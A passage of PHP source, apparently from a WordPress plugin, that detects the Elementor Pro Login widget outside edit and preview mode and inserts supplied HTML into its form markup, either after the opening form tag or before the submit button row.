        if ( !class_exists( '\\Elementor\\Widget_Base' ) || !$widget instanceof \Elementor\Widget_Base ) {
            return false;
        }
        if ( 'login' !== $widget->get_name() ) {
            return false;
        }
        if ( class_exists( '\\Elementor\\Plugin' ) && isset( \Elementor\Plugin::$instance ) ) {
            $elementor = \Elementor\Plugin::$instance;
            if ( isset( $elementor->editor ) && is_object( $elementor->editor ) && method_exists( $elementor->editor, 'is_edit_mode' ) && $elementor->editor->is_edit_mode() ) {
                return false;
            }
            if ( isset( $elementor->preview ) && is_object( $elementor->preview ) && method_exists( $elementor->preview, 'is_preview_mode' ) && $elementor->preview->is_preview_mode() ) {
                return false;
            }
        }
        return true;
    }

    /**
     * Insert HTML into the Elementor Pro Login widget's form markup.
     *
     * Positions:
     * - 'after_form_open': right after the opening <form> tag.
     * - 'before_submit': before the <div> that opens the submit button row
     *   (class elementor-field-type-submit), or before </form> if that row is missing.
     *
     * Content without a <form> tag, e.g. the widget's "You are logged in" message,
     * is returned unchanged.
     *
     * @since 9.3.4
     *
     * @param string $content  Widget HTML.
     * @param string $html     HTML to insert.
     * @param string $position 'after_form_open' or 'before_submit'.
     * @return string
     */
    public function insert_into_elementor_login_form( $content, $html, $position = 'before_submit' ) {
        $content = (string) $content;
        $html = (string) $html;
        if ( '' === $html ) {
            return $content;
        }
        $form_start = stripos( $content, '<form' );
        if ( false === $form_start ) {
            return $content;
        }
        $form_tag_end = strpos( $content, '>', $form_start );
        if ( false === $form_tag_end ) {
            return $content;
        }
        if ( 'after_form_open' === $position ) {
            return substr_replace(
                $content,
                $html,
                $form_tag_end + 1,
                0
            );
        }
        // before_submit: find the opening <div> of the submit button row.
        $submit_class_pos = strpos( $content, 'elementor-field-type-submit', $form_tag_end );
        if ( false !== $submit_class_pos ) {
            $before_submit_class = substr( $content, 0, $submit_class_pos );
            $submit_div_start = strripos( $before_submit_class, '<div' );
            if ( false !== $submit_div_start && $submit_div_start > $form_tag_end ) {
                return substr_replace(
                    $content,
                    $html,
                    $submit_div_start,
                    0
                );
            }
        }
        $form_end = stripos( $content, '</form>', $form_tag_end );
        if ( false !== $form_end ) {
            return substr_replace(
                $content,
                $html,
                $form_end,
                0
            );
        }
        return $content;
    }

}
